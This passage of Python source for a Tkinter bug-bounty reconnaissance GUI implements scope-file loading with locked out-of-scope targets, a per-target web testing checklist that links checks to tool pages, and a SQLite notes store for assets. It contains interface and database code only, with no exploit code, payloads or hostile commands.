            lines = [ln.strip() for ln in text.splitlines() if ln.strip()]
            if lines:
                return lines[0] + (f" +{len(lines) - 1} more" if len(lines) > 1 else "")
        return ""

    def _run_started(self, target_fn):
        page, extra = self.notebook.select(), self.RUN_NAMES.get(target_fn.__name__)
        self._runs.append({
            "page": page, "name": f"{page}: {extra}" if extra else page,
            "input": self._run_input(), "at": time.strftime("%H:%M"),
            "start": time.time(), "end": None, "result": "Running…", "error": None,
            "before": {key: self.state.get(key) for key, _l, _p in self.DASH_TILES}})

    def _note_found(self):
        """Credit results that changed since the latest run began to that run:
        they outlive a change of target, so a bare count could mislead."""
        if self._runs and self._runs[-1]["before"]:
            run = self._runs[-1]
            for key, old in run["before"].items():
                if self.state.get(key) is not old:
                    self._found_from[key] = run["input"]

    def _run_finished(self):
        self._note_found()
        run = self._runs[-1]
        run.update(end=time.time(), before=None, result=(
            f"Error: {run['error']}" if run["error"] else
            "Stopped" if self.stop_requested else "Finished"))
        self._dash_refresh()

    def _make_output(self, parent):
        frame = ttk.Frame(parent)
        frame.grid(row=10, column=0, columnspan=4, sticky="nsew", padx=5, pady=5)
        parent.grid_rowconfigure(10, weight=1)
        if not parent.grid_columnconfigure(1)["weight"]:    # label + field pages
            parent.grid_columnconfigure(0, weight=1)        # stretch the field only
        frame.rowconfigure(0, weight=1)
        frame.columnconfigure(0, weight=1)

        text = tk.Text(frame, wrap=tk.WORD, state="disabled",
                       font=("Courier New", 10), relief=tk.FLAT, bd=0)
        text.grid(row=0, column=0, sticky="nsew")
        sb = ttk.Scrollbar(frame, command=text.yview)
        sb.grid(row=0, column=1, sticky="ns")
        text["yscrollcommand"] = sb.set
        text._gr_output = True   # marks the Save/Clear "active tab" target
        return text

    # --- Tab: Scope ------------------------------------------------------- #
    # Must match the page names exactly: _select_tab() looks them up.
    STAGE_TARGETS = ["Subdomains", "Live Hosts", "URLs & Patterns",
                     "Ports", "Nuclei", "Dir Busting"]

    def _build_scope_tab(self):
        tab = ttk.Frame(self.notebook, padding=10)
        self.notebook.add(tab, text="Scope")
        tab.columnconfigure(0, weight=1)
        tab.rowconfigure(3, weight=1)

        top = ttk.Frame(tab)
        top.grid(row=0, column=0, sticky="ew")
        top.columnconfigure(2, weight=1)
        btn = ttk.Button(top, text="Load scope file (.txt / .csv / .json)…",
                         command=self._scope_load_file)
        btn.grid(row=0, column=0, padx=(0, 8))
        self.run_buttons.append(btn)
        self.scope_enforce = tk.BooleanVar(value=True)
        ttk.Checkbutton(top, text="Enforce scope (block out-of-scope targets everywhere)",
                        variable=self.scope_enforce).grid(row=0, column=1, padx=4)
        self.scope_label = ttk.Label(top, text="No scope loaded.", anchor="e")
        self.scope_label.grid(row=0, column=2, sticky="e")

        ctl = ttk.Frame(tab)
        ctl.grid(row=1, column=0, sticky="ew", pady=(8, 2))
        ttk.Button(ctl, text="Check all in-scope",
                   command=lambda: self._scope_check_all(True)).pack(side="left")
        ttk.Button(ctl, text="Uncheck all",
                   command=lambda: self._scope_check_all(False)).pack(side="left", padx=4)
        ttk.Button(ctl, text="Invert", command=self._scope_invert).pack(side="left")
        ttk.Label(ctl, text="   Filter:").pack(side="left")
        self.scope_search = tk.StringVar()
        self.scope_search.trace_add("write", lambda *a: self._scope_populate())
        ttk.Entry(ctl, textvariable=self.scope_search, width=22).pack(side="left", padx=4)

        ttk.Label(tab, text="Tick the targets you want to test (out-of-scope rows are "
                            "locked). Click the ✓ column to toggle.", foreground="#888"
                  ).grid(row=2, column=0, sticky="w")

        wrap = ttk.Frame(tab)
        wrap.grid(row=3, column=0, sticky="nsew")
        wrap.rowconfigure(0, weight=1)
        wrap.columnconfigure(0, weight=1)
        cols = ("sel", "scope", "host", "raw")
        self.scope_tree = ttk.Treeview(wrap, columns=cols, show="headings",
                                       selectmode="none")
        for col, label, width, stretch in (("sel", "✓", 34, False),
                                           ("scope", "Scope", 70, False),
                                           ("host", "Host / target", 300, True),
                                           ("raw", "Raw identifier", 320, True)):
            self.scope_tree.heading(col, text=label)
            self.scope_tree.column(col, width=width, stretch=stretch,
                                   anchor="center" if col in ("sel", "scope") else "w")
        self.scope_tree.grid(row=0, column=0, sticky="nsew")
        sb = ttk.Scrollbar(wrap, command=self.scope_tree.yview)
        sb.grid(row=0, column=1, sticky="ns")
        self.scope_tree["yscrollcommand"] = sb.set
        self.scope_tree.tag_configure("out", foreground="#c0392b")
        self.scope_tree.bind("<Button-1>", self._scope_click)

        send = ttk.Frame(tab)
        send.grid(row=4, column=0, sticky="ew", pady=(6, 2))
        ttk.Label(send, text="Send checked targets to:").pack(side="left")
        self.scope_dest = ttk.Combobox(send, state="readonly", width=20,
                                       values=self.STAGE_TARGETS)
        self.scope_dest.set(self.STAGE_TARGETS[1])
        self.scope_dest.pack(side="left", padx=4)
        ttk.Button(send, text="Send", command=self._scope_send).pack(side="left")
        self.scope_count = ttk.Label(send, text="")
        self.scope_count.pack(side="left", padx=8)

        log = ttk.Frame(tab)
        log.grid(row=5, column=0, sticky="ew", pady=(6, 0))
        log.columnconfigure(0, weight=1)
        text = tk.Text(log, wrap=tk.WORD, state="disabled", height=4,
                       font=("Courier New", 10), relief=tk.FLAT, bd=0)
        text.grid(row=0, column=0, sticky="ew")
        text._gr_output = True
        self.outputs["scope"] = text   # output pane of the Scope page

    def _scope_load_file(self):
        path = filedialog.askopenfilename(
            title="Load scope file",
            filetypes=[("Scope files", "*.txt *.csv *.json *.lst"),
                       ("All files", "*.*")])
        if not path:
            return
        try:
            entries = parse_scope_file(path)
        except Exception as e:
            messagebox.showerror("Scope", f"Could not parse {os.path.basename(path)}:\n{e}")
            return
        self.scope["entries"] = entries
        self.scope["file"] = path
        self.scope["in_pats"] = [scope_pattern(e["host"]) for e in entries
                                 if e["scope"] == "in"]
        self.scope["out_pats"] = [scope_pattern(e["host"], subdomains=True)
                                  for e in entries if e["scope"] == "out"]
        self._scope_checked = {}
        n_in = sum(1 for e in entries if e["scope"] == "in")
        self.scope_label.config(text=f"{os.path.basename(path)} — {len(entries)} targets, "
                                     f"{n_in} in-scope")
        self.append(self.outputs["scope"],
                    f"[+] Loaded {len(entries)} targets ({n_in} in-scope, "
                    f"{len(entries) - n_in} out) from {path}\n")
        self._scope_populate()
        self.update_status(f"Scope loaded: {n_in} in-scope targets")
        self._notes_sync_scope(path, entries)

    def _scope_populate(self):
        tree = self.scope_tree
        tree.delete(*tree.get_children())
        needle = self.scope_search.get().strip().lower()
        for i, e in enumerate(self.scope["entries"]):
            if needle and needle not in e["host"].lower() and needle not in e["raw"].lower():
                continue
            iid = f"e{i}"
            checked = self._scope_checked.get(iid, False)
            mark = "☑" if checked else ("☐" if e["scope"] == "in" else "🔒")
            tree.insert("", tk.END, iid=iid,
                        values=(mark, e["scope"], e["host"], e["raw"]),
                        tags=("out",) if e["scope"] == "out" else ())
        self._scope_update_count()

    def _scope_click(self, event):
        if self.scope_tree.identify("region", event.x, event.y) != "cell":
            return
        iid = self.scope_tree.identify_row(event.y)
        if not iid:
            return
        idx = int(iid[1:])
        if self.scope["entries"][idx]["scope"] != "in":
            return   # out-of-scope rows are locked
        self._scope_checked[iid] = not self._scope_checked.get(iid, False)
        self.scope_tree.set(iid, "sel", "☑" if self._scope_checked[iid] else "☐")
        self._scope_update_count()

    def _scope_check_all(self, value):
        for i, e in enumerate(self.scope["entries"]):
            if e["scope"] == "in":
                self._scope_checked[f"e{i}"] = value
        self._scope_populate()

    def _scope_invert(self):
        for i, e in enumerate(self.scope["entries"]):
            if e["scope"] == "in":
                iid = f"e{i}"
                self._scope_checked[iid] = not self._scope_checked.get(iid, False)
        self._scope_populate()

    def _scope_update_count(self):
        n = sum(1 for v in self._scope_checked.values() if v)
        self.scope_count.config(text=f"{n} checked")

    def scope_checked_hosts(self):
        return [self.scope["entries"][int(iid[1:])]["host"]
                for iid, on in self._scope_checked.items() if on]

    def _scope_send(self):
        hosts = self.scope_checked_hosts()
        if not hosts:
            messagebox.showinfo("Scope", "No targets checked.")
            return
        # strip wildcards for stages that want a concrete host/domain
        plain = [h[2:] if h.startswith("*.") else h for h in hosts]
        dest = self.scope_dest.get()
        widget_map = {
            "Subdomains": ("entry", "domain_entry"),
            "Live Hosts": ("text", "hosts_input"),
            "URLs & Patterns": ("entry", "url_entry"),
            "Ports": ("entry", "port_entry"),
            "Nuclei": ("text", "vuln_input"),
            "Dir Busting": ("text", "dirbust_input"),
        }
        kind, attr = widget_map[dest]
        widget = getattr(self, attr)
        if kind == "text":
            widget.delete("1.0", tk.END)
            widget.insert("1.0", "\n".join(plain))
            msg = f"{len(plain)} target(s)"
        else:
            widget.delete(0, tk.END)
            widget.insert(0, plain[0])
            msg = f"'{plain[0]}'" + (f" (+{len(plain) - 1} more ignored; "
                                     "this stage takes one)" if len(plain) > 1 else "")
        self._select_tab(dest)
        self.update_status(f"Sent {msg} to {dest}")

    def _select_tab(self, label):
        """Open a page by its name."""
        if label in self.notebook.tabs():
            self.notebook.select(label)

    # --- Page: Checklist — per-target web app testing checklist ------------ #
    # Checks come from checklist.json:
    #   {"url": ..., "sections": [{"section": ..., "pages": [{"title": ..., "url": ...,
    #    "checks": [[id, priority 0-4, title, optional url], ...]}]}]}
    # Progress is stored per target in notes.db. Tk main thread only.
    CL_MARKS = {"": "☐", "done": "☑", "finding": "⚑", "n/a": "–"}
    # First match wins: (words in the check title, page that helps with it).
    CL_TOOLS = (
        (r'\bssrf\b', "SSRF"), (r'\bcors\b', "CORS"), (r'\bcrlf\b|response splitting', "CRLF"),
        (r'open.redirect', "Open Redirect"), (r'takeover.*(?:cname|dns|subdomain)|'
                                              r'(?:cname|subdomain).*takeover', "Takeover"),
        (r'\bsqli\b|sql injection', "SQLi · SQLMap"),
        (r'\blfi\b|path.traversal|file read|local file', "LFI · LFImap"),
        (r'\bxss\b', "XSS · Dalfox"), (r'graphql|swagger|openapi|api schema', "API Routes"),
        (r'403', "403 Bypass"), (r'v(?:irtual )?hosts?\b', "Vhosts"),
        (r'\bwpscan\b|wordpress', "WPScan"),
        (r'\.git\b|\.env\b|exposed|backup|vcs', "Exposure"),
        (r'source.?maps?|\bjs\b|javascript|client code', "JS & Secrets"),
        (r'secrets?\b.*(?:repo|github|git)', "Secrets"),
        (r'\barjun\b|param names|hidden param', "Parameters"),
        (r'subdomain|passive sources|\bct.?log', "Subdomains"),
        (r'\bports?\b|\bnmap\b', "Ports"), (r'\bhttpx\b|fingerprint', "Live Hosts"),
        (r'content.*discovery|directory|file brute', "Dir Busting"),
        (r'known url|crawl', "URLs & Patterns"), (r'\bcve-\d|\bnuclei\b', "Nuclei"))

    @staticmethod
    def _load_checklist():
        path = os.path.join(os.path.dirname(os.path.abspath(__file__)), "checklist.json")
        try:
            with open(path, encoding="utf-8") as f:
                return json.load(f)
        except (OSError, ValueError):
            return None

    @classmethod
    def _cl_tool_for(cls, title):
        return next((page for rx, page in cls.CL_TOOLS if re.search(rx, title, re.I)), "")

    def _cl_db(self):
        db = self._notes_db()
        db.execute("""CREATE TABLE IF NOT EXISTS checklist (
                          target   TEXT NOT NULL,
                          check_id TEXT NOT NULL,
                          status   TEXT NOT NULL DEFAULT '',
                          note     TEXT NOT NULL DEFAULT '',
                          updated  TEXT NOT NULL,
                          PRIMARY KEY (target, check_id))""")
        return db

    def _build_checklist_page(self):
        tab = ttk.Frame(self.notebook, padding=10)
        self.notebook.add(tab, text="Checklist")
        tab.columnconfigure(0, weight=1)
        tab.rowconfigure(2, weight=1)
        self.checklist = self._load_checklist()
        if not self.checklist:
            ttk.Label(tab, text="checklist.json is missing or unreadable. It belongs next "
                                "to ghostrecon.py.").grid(sticky="w")
            return
        self._cl_state = {}         # check id -> (status, note) for the shown target
        self._cl_info = {}          # check id -> (priority, title, url, tool page)

        ctl = ttk.Frame(tab)
        ctl.grid(row=0, column=0, sticky="ew")
        ttk.Label(ctl, text="Target:").pack(side="left")
        self.cl_target = ttk.Combobox(ctl, width=24, postcommand=self._cl_fill_targets)
        self.cl_target.pack(side="left", padx=4)
        for ev in ("<<ComboboxSelected>>", "<Return>", "<FocusOut>"):
            self.cl_target.bind(ev, lambda e: self._cl_switch_target())
        ttk.Label(ctl, text="  Priority:").pack(side="left")
        self.cl_prio = ttk.Combobox(ctl, state="readonly", width=8,
                                    values=["all", "P1", "P1–P2", "P1–P3"])
        self.cl_prio.set("all")
        self.cl_prio.pack(side="left", padx=4)
        ttk.Label(ctl, text="  Show:").pack(side="left")
        self.cl_show = ttk.Combobox(ctl, state="readonly", width=8,
                                    values=["all", "open", "done", "finding", "n/a"])
        self.cl_show.set("all")
        self.cl_show.pack(side="left", padx=4)
        for box in (self.cl_prio, self.cl_show):
            box.bind("<<ComboboxSelected>>", lambda e: self._cl_rebuild())
        ttk.Label(ctl, text="  Search:").pack(side="left")
        self.cl_search = tk.StringVar()
        self.cl_search.trace_add("write", lambda *a: self._cl_rebuild())
        ttk.Entry(ctl, textvariable=self.cl_search, width=20).pack(
            side="left", padx=4, fill="x", expand=True)

        self.cl_progress = ttk.Label(tab, text="")
        self.cl_progress.grid(row=1, column=0, sticky="w", pady=6)

        wrap = ttk.Frame(tab)
        wrap.grid(row=2, column=0, sticky="nsew")
        wrap.rowconfigure(0, weight=1)
        wrap.columnconfigure(0, weight=1)
        self.cl_tree = ttk.Treeview(wrap, columns=("prio", "tool", "note"),
                                    selectmode="extended")
        for col, label, width, stretch in (("#0", "Check", 540, True),
                                           ("prio", "Priority", 75, False),
                                           ("tool", "Tool page", 130, False),
                                           ("note", "Note", 160, True)):
            self.cl_tree.heading(col, text=label, anchor="w")
            self.cl_tree.column(col, width=width, stretch=stretch, anchor="w")
        self.cl_tree.grid(row=0, column=0, sticky="nsew")
        sb = ttk.Scrollbar(wrap, command=self.cl_tree.yview)
        sb.grid(row=0, column=1, sticky="ns")
        self.cl_tree["yscrollcommand"] = sb.set
        self.cl_tree.tag_configure("done", foreground="#888888")
        self.cl_tree.tag_configure("n/a", foreground="#888888")
        self.cl_tree.tag_configure("finding", foreground="#e67e22")
        self.cl_tree.bind("<<TreeviewSelect>>", self._cl_on_select)
        self.cl_tree.bind("<space>", lambda e: (self._cl_toggle_done(), "break")[1])

        note = ttk.Frame(tab)
        note.grid(row=3, column=0, sticky="ew", pady=(6, 0))
        note.columnconfigure(1, weight=1)
        ttk.Label(note, text="Note:").grid(row=0, column=0)
        self.cl_note = ttk.Entry(note, state="disabled")
        self.cl_note.grid(row=0, column=1, sticky="ew", padx=4)
        self._cl_note_for = None            # check id the note box belongs to
        self.cl_note.bind("<Return>", lambda e: self._cl_save_note())
        self.cl_note.bind("<FocusOut>", lambda e: self._cl_save_note())

        bar = ttk.Frame(tab)
        bar.grid(row=4, column=0, sticky="ew", pady=(6, 0))
        for label, status in (("Done (space)", "done"), ("Finding", "finding"),
                              ("N/A", "n/a"), ("Reset", "")):
            ttk.Button(bar, text=label, command=lambda s=status: self._cl_mark(s)).pack(
                side="left", padx=(0, 4))
        ttk.Button(bar, text="How to test (web)", command=self._cl_open_steps).pack(
            side="right")
        self.cl_goto = ttk.Button(bar, text="Go to tool page", state="disabled",
                                  command=self._cl_open_tool)
        self.cl_goto.pack(side="right", padx=4)
        ttk.Label(tab, text="Marking a page or section applies to every check shown in it. "
                            "Steps and payloads open in your browser.",
                  foreground="#888").grid(
            row=5, column=0, sticky="w", pady=(6, 0))

        for sec in self.checklist["sections"]:
            for page in sec["pages"]:
                for cid, prio, title, *url in page["checks"]:
                    self._cl_info[cid] = (prio, title, url[0] if url else page["url"],
                                          self._cl_tool_for(title))
        self._cl_shown = ""         # target whose progress is on screen
        self._cl_rebuild()

    def _cl_fill_targets(self):
        """Dropdown: current target, targets with progress, then noted assets."""
        db = self._cl_db()
        rows = [r[0] for r in db.execute("SELECT target FROM checklist GROUP BY target "
                                         "ORDER BY MAX(updated) DESC")]
        rows += [r[0] for r in db.execute("SELECT DISTINCT host FROM assets WHERE "
                                          "scope != 'out' ORDER BY host LIMIT 500")]
        cur = self.state.get("target")
        self.cl_target["values"] = list(dict.fromkeys(([cur] if cur else []) + rows))

    def _cl_on_show(self):
        """Page opened: offer the target being scanned if none is chosen yet."""
        if self.checklist and not self.cl_target.get().strip() and self.state.get("target"):
            self.cl_target.set(self.state["target"])
            self._cl_switch_target()

    def _cl_switch_target(self):
        target = self.cl_target.get().strip().lower()
        if target == self._cl_shown:
            return
        self._cl_save_note()
        self._cl_note_for = None    # the box still holds the old target's note
        self._cl_shown = target
        self._cl_state = {cid: (status, note) for cid, status, note in self._cl_db().execute(
            "SELECT check_id, status, note FROM checklist WHERE target = ?", (target,))} \
            if target else {}
        self._cl_rebuild()

    def _cl_label(self, cid):
        return f"{self.CL_MARKS[self._cl_state.get(cid, ('', ''))[0]]}  {self._cl_info[cid][1]}"

    def _cl_rebuild(self):
        """Fill the tree from the filters, keeping what was expanded/selected."""
        tree, want = self.cl_tree, self.cl_search.get().strip().lower()
        self._cl_save_note()
        was_open = {i for s in tree.get_children() for i in (s, *tree.get_children(s))
                    if tree.item(i, "open")}
        selected = tree.selection()
        tree.delete(*tree.get_children())
        cap = {"P1": 1, "P1–P2": 2, "P1–P3": 3}.get(self.cl_prio.get(), 9)
        show = self.cl_show.get()
        filtered = bool(want) or show not in ("all", "open")
        for si, sec in enumerate(self.checklist["sections"]):
            sid = tree.insert("", tk.END, iid=f"s{si}", tags=("section",),
                              open=filtered or f"s{si}" in was_open)
            for pi, page in enumerate(sec["pages"]):
                hits = []
                for cid, prio, title, *_url in page["checks"]:
                    status = self._cl_state.get(cid, ("", ""))[0]
                    if (prio or (1 if cap == 9 else 9)) > cap or \
                            (show != "all" and (status or "open") != show) or \
                            (want and want not in f"{title} {page['title']}".lower()):
                        continue
                    hits.append(cid)
                # Reference pages have no checks: keep them as plain links.
                if not hits and (page["checks"] or filtered):
                    continue
                pid = tree.insert(sid, tk.END, iid=f"p{si}.{pi}",
                                  open=filtered or f"p{si}.{pi}" in was_open)
                for cid in hits:
                    prio, _t, _u, tool = self._cl_info[cid]
                    status, note = self._cl_state.get(cid, ("", ""))
                    tree.insert(pid, tk.END, iid=cid, text=self._cl_label(cid),
                                values=(f"P{prio}" if prio else "", tool, note),
                                tags=(status,) if status else ())
            if not tree.get_children(sid):
                tree.delete(sid)
        tree.selection_set([i for i in selected if tree.exists(i)])
        self._cl_on_select()
        self._cl_counts()

    def _cl_counts(self):
        """Refresh the per-section/page counters and the progress line."""
        def handled(checks):
            return sum(1 for c in checks if self._cl_state.get(c[0], ("", ""))[0])
        for si, sec in enumerate(self.checklist["sections"]):
            every = [c for p in sec["pages"] for c in p["checks"]]
            if self.cl_tree.exists(f"s{si}"):
                self.cl_tree.item(f"s{si}", text=sec["section"] + (
                    f"  ({handled(every)}/{len(every)})" if every else "  (reference)"))
            for pi, page in enumerate(sec["pages"]):
                if self.cl_tree.exists(f"p{si}.{pi}"):
                    n = len(page["checks"])
                    self.cl_tree.item(f"p{si}.{pi}", text=page["title"] + (
                        f"  ({handled(page['checks'])}/{n})" if n else ""))
        by = {}
        for cid, (status, _n) in self._cl_state.items():
            if status and cid in self._cl_info:
                by[status] = by.get(status, 0) + 1
        self.cl_progress.config(text=(
            f"{self._cl_shown}: {sum(by.values())} of {len(self._cl_info)} checks handled — "
            f"{by.get('done', 0)} done, {by.get('finding', 0)} finding(s), "
            f"{by.get('n/a', 0)} n/a") if self._cl_shown else
            f"{len(self._cl_info)} checks. Enter a target above to track progress for it.")

    def _cl_selected(self):
        """Selected check ids; a page or section stands for its visible checks."""
        out = []
        for iid in self.cl_tree.selection():
            stack = [iid]
            while stack:
                i = stack.pop(0)
                if i in self._cl_info:
                    out.append(i)
                stack = list(self.cl_tree.get_children(i)) + stack
        return list(dict.fromkeys(out))

    def _cl_store(self, cid, status, note):
        db = self._cl_db()
        if status or note:
            db.execute("INSERT INTO checklist VALUES (?,?,?,?,?) ON CONFLICT(target, check_id)"
                       " DO UPDATE SET status=excluded.status, note=excluded.note, "
                       "updated=excluded.updated",
                       (self._cl_shown, cid, status, note, self._now()))
            self._cl_state[cid] = (status, note)
        else:
            db.execute("DELETE FROM checklist WHERE target=? AND check_id=?",
                       (self._cl_shown, cid))
            self._cl_state.pop(cid, None)
        if self.cl_tree.exists(cid):
            self.cl_tree.item(cid, text=self._cl_label(cid), tags=(status,) if status else ())
            self.cl_tree.set(cid, "note", note)

    def _cl_mark(self, status):
        self._cl_switch_target()
        cids = self._cl_selected()
        if not cids:
            return
        if not self._cl_shown:
            messagebox.showinfo("Checklist", "Enter a target first, e.g. app.example.com")
            return
        if len(cids) > 25 and not messagebox.askyesno(
                "Checklist", f"Change {len(cids)} checks for {self._cl_shown}?"):
            return
        for cid in cids:
            self._cl_store(cid, status, self._cl_state.get(cid, ("", ""))[1])
        self._cl_db().commit()
        self._cl_counts()

    def _cl_toggle_done(self):
        cids = self._cl_selected()
        if cids:
            every = all(self._cl_state.get(c, ("", ""))[0] == "done" for c in cids)
            self._cl_mark("" if every else "done")

    def _cl_on_select(self, _event=None):
        self._cl_save_note()
        sel = self.cl_tree.selection()
        one = sel[0] if len(sel) == 1 and sel[0] in self._cl_info else None
        self.cl_goto.config(state="normal" if one and self._cl_info[one][3] else "disabled")
        self.cl_note.config(state="normal")
        self.cl_note.delete(0, tk.END)
        if one and self._cl_shown:
            self.cl_note.insert(0, self._cl_state.get(one, ("", ""))[1])
            self._cl_note_for = one
        else:
            self._cl_note_for = None
            self.cl_note.config(state="disabled")

    def _cl_save_note(self):
        cid = self._cl_note_for
        if cid and self._cl_shown:
            status, old = self._cl_state.get(cid, ("", ""))
            new = self.cl_note.get().strip()
            if new != old:
                self._cl_store(cid, status, new)
                self._cl_db().commit()

    def _cl_open_steps(self):
        import webbrowser
        sel = self.cl_tree.selection()
        iid = sel[0] if sel else ""
        if iid in self._cl_info:
            url = self._cl_info[iid][2]
        elif iid.startswith("p"):
            si, pi = map(int, iid[1:].split("."))
            url = self.checklist["sections"][si]["pages"][pi]["url"]
        else:
            url = self.checklist["url"]
        webbrowser.open_new_tab(url)

    def _cl_open_tool(self):
        sel = self.cl_tree.selection()
        if len(sel) == 1 and sel[0] in self._cl_info and self._cl_info[sel[0]][3]:
            self._select_tab(self._cl_info[sel[0]][3])

    def _cl_export(self):
        """Save the shown target's progress as Markdown."""
        self._cl_save_note()
        if not self._cl_state:
            messagebox.showinfo("Checklist", "Nothing to export for this target yet.")
            return
        path = filedialog.asksaveasfilename(
            defaultextension=".md", initialfile=f"checklist_{sanitize_for_path(self._cl_shown)}.md",
            filetypes=[("Markdown", "*.md"), ("All files", "*.*")])
        if not path:
            return
        out = [f"# Checklist — {self._cl_shown}", "", self.cl_progress.cget("text"), ""]
        for sec in self.checklist["sections"]:
            for page in sec["pages"]:
                rows = [c for c in page["checks"] if c[0] in self._cl_state]
                if rows:
                    out += [f"## {sec['section']}: {page['title']}", ""]
                    for cid, prio, title, *_u in rows:
                        status, note = self._cl_state[cid]
                        out.append(f"- [{'x' if status else ' '}] {f'P{prio} ' if prio else ''}"
                                   f"{title} — **{status or 'open'}**"
                                   + (f" — {note}" if note else ""))
                    out.append("")
        with open(path, "w", encoding="utf-8") as f:
            f.write("\n".join(out) + "\n")
        self.update_status(f"Checklist saved to {path}")

    # --- Tab: Notes — per-asset notebook backed by SQLite ------------------ #
    # Every scope asset (auto-imported when a scope file loads) plus anything
    # added by hand gets a row; each row carries a status, tags and free-form
    # notes. Stored in ~/.config/ghostrecon/notes.db so notes survive restarts
    # and accumulate across sessions. Only touched from the Tk main thread.
    NOTE_STATUSES = ["untested", "in progress", "interesting", "finding",
                     "reported", "done", "ignore"]

    @staticmethod
    def _notes_db_path():
        return os.path.expanduser("~/.config/ghostrecon/notes.db")

    def _notes_db(self):
        if getattr(self, "_notes_conn", None) is None:
            path = self._notes_db_path()
            os.makedirs(os.path.dirname(path), exist_ok=True)
            fresh = not os.path.exists(path)
            self._notes_conn = sqlite3.connect(path)
            self._notes_conn.execute("""
                CREATE TABLE IF NOT EXISTS assets (
                    id      INTEGER PRIMARY KEY,
                    program TEXT NOT NULL,
                    host    TEXT NOT NULL,
                    scope   TEXT NOT NULL DEFAULT 'manual',
                    status  TEXT NOT NULL DEFAULT 'untested',
                    tags    TEXT NOT NULL DEFAULT '',
                    notes   TEXT NOT NULL DEFAULT '',
                    created TEXT NOT NULL,
                    updated TEXT NOT NULL,
                    UNIQUE(program, host))""")
            self._notes_conn.commit()
            if fresh:
                os.chmod(path, 0o600)   # notes may hold creds/tokens found in testing
        return self._notes_conn

    @staticmethod
    def _now():
        return datetime.datetime.now().strftime("%Y-%m-%d %H:%M")

    def _build_notes_tab(self):
        tab = ttk.Frame(self.notebook, padding=10)
        self.notebook.add(tab, text="Notes")
        tab.columnconfigure(0, weight=1)
        tab.rowconfigure(1, weight=1)
        self._notes_current = None      # asset id shown in the editor
        self._notes_save_job = None     # pending debounced autosave

        ctl = ttk.Frame(tab)
        ctl.grid(row=0, column=0, sticky="ew", pady=(0, 6))
        ttk.Label(ctl, text="Program:").pack(side="left")
        self.notes_program = ttk.Combobox(ctl, state="readonly", width=24)
        self.notes_program.pack(side="left", padx=4)
        self.notes_program.bind("<<ComboboxSelected>>", lambda e: self._notes_refresh())
        ttk.Label(ctl, text="  Status:").pack(side="left")
        self.notes_status_filter = ttk.Combobox(ctl, state="readonly", width=12,
                                                values=["all"] + self.NOTE_STATUSES)
        self.notes_status_filter.set("all")
        self.notes_status_filter.pack(side="left", padx=4)
        self.notes_status_filter.bind("<<ComboboxSelected>>",
                                      lambda e: self._notes_refresh())
        ttk.Label(ctl, text="  Search:").pack(side="left")
        self.notes_search = tk.StringVar()
        self.notes_search.trace_add("write", lambda *a: self._notes_refresh())
        ttk.Entry(ctl, textvariable=self.notes_search, width=24).pack(side="left", padx=4)
        ttk.Label(ctl, text="(host, tags or note text)", foreground="#888"
                  ).pack(side="left")

        pane = ttk.PanedWindow(tab, orient=tk.HORIZONTAL)
        pane.grid(row=1, column=0, sticky="nsew")

        # Left: asset list
        left = ttk.Frame(pane)
        left.rowconfigure(0, weight=1)
        left.columnconfigure(0, weight=1)
        cols = ("host", "scope", "status", "n", "updated")
        self.notes_tree = ttk.Treeview(left, columns=cols, show="headings",
                                       selectmode="browse")
        for col, label, width, stretch in (("host", "Asset", 220, True),
                                           ("scope", "Scope", 60, False),
                                           ("status", "Status", 90, False),
                                           ("n", "📝", 30, False),
                                           ("updated", "Updated", 130, False)):
            self.notes_tree.heading(col, text=label)
            self.notes_tree.column(col, width=width, stretch=stretch,
                                   anchor="w" if col == "host" else "center")
        self.notes_tree.grid(row=0, column=0, sticky="nsew")
        sb = ttk.Scrollbar(left, command=self.notes_tree.yview)
        sb.grid(row=0, column=1, sticky="ns")
        self.notes_tree["yscrollcommand"] = sb.set
        self.notes_tree.tag_configure("out", foreground="#c0392b")
        self.notes_tree.tag_configure("finding", foreground="#e67e22")
        self.notes_tree.bind("<<TreeviewSelect>>", self._notes_on_select)

        btns = ttk.Frame(left)
        btns.grid(row=1, column=0, columnspan=2, sticky="ew", pady=(6, 0))
        ttk.Button(btns, text="Add asset…", command=self._notes_add_dialog
                   ).pack(side="left")
        ttk.Button(btns, text="Import found subs",
                   command=self._notes_import_discovered).pack(side="left", padx=4)
        ttk.Button(btns, text="Delete", command=self._notes_delete).pack(side="left")
        ttk.Button(btns, text="Export .md…", command=self._notes_export
                   ).pack(side="right")
        pane.add(left, weight=1)

        # Right: editor for the selected asset
        right = ttk.Frame(pane, padding=(10, 0, 0, 0))
        right.columnconfigure(1, weight=1)
        right.rowconfigure(3, weight=1)
        self.notes_title = ttk.Label(right, text="Select an asset",
                                     font=("Helvetica", 13, "bold"))
        self.notes_title.grid(row=0, column=0, columnspan=3, sticky="w", pady=(0, 6))
        ttk.Label(right, text="Status:").grid(row=1, column=0, sticky="w")
        self.notes_status = ttk.Combobox(right, state="disabled", width=14,
                                         values=self.NOTE_STATUSES)
        self.notes_status.grid(row=1, column=1, sticky="w", padx=4, pady=2)
        self.notes_status.bind("<<ComboboxSelected>>", lambda e: self._notes_save())
        ttk.Label(right, text="Tags:").grid(row=2, column=0, sticky="w")
        self.notes_tags = ttk.Entry(right, state="disabled")
        self.notes_tags.grid(row=2, column=1, columnspan=2, sticky="ew", padx=4, pady=2)
        self.notes_tags.bind("<KeyRelease>", lambda e: self._notes_schedule_save())

        self.notes_text = tk.Text(right, wrap=tk.WORD, undo=True, state="disabled",
                                  font=("Courier New", 10), relief=tk.FLAT, bd=0)
        self.notes_text.grid(row=3, column=0, columnspan=3, sticky="nsew", pady=(6, 0))
        nsb = ttk.Scrollbar(right, command=self.notes_text.yview)
        nsb.grid(row=3, column=3, sticky="ns", pady=(6, 0))
        self.notes_text["yscrollcommand"] = nsb.set
        self.notes_text.bind("<KeyRelease>", lambda e: self._notes_schedule_save())
        self.notes_text.bind("<Control-s>", lambda e: (self._notes_save(), "break")[1])

        foot = ttk.Frame(right)
        foot.grid(row=4, column=0, columnspan=3, sticky="ew", pady=(4, 0))
        ttk.Button(foot, text="Insert timestamp",
                   command=self._notes_insert_timestamp).pack(side="left")
        self.notes_saved = ttk.Label(foot, text="", foreground="#888")
        self.notes_saved.pack(side="right")
        pane.add(right, weight=2)

        self._notes_refresh()

    # Data access ---------------------------------------------------------- #
    def _notes_upsert(self, program, host, scope):
        """Insert an asset if new; refresh its scope label if it already exists.
        Never touches existing notes/status. Returns True if a row was added."""
        db, now = self._notes_db(), self._now()
        cur = db.execute("INSERT OR IGNORE INTO assets(program, host, scope, created, "
                         "updated) VALUES (?,?,?,?,?)", (program, host, scope, now, now))
        if not cur.rowcount and scope != "manual":
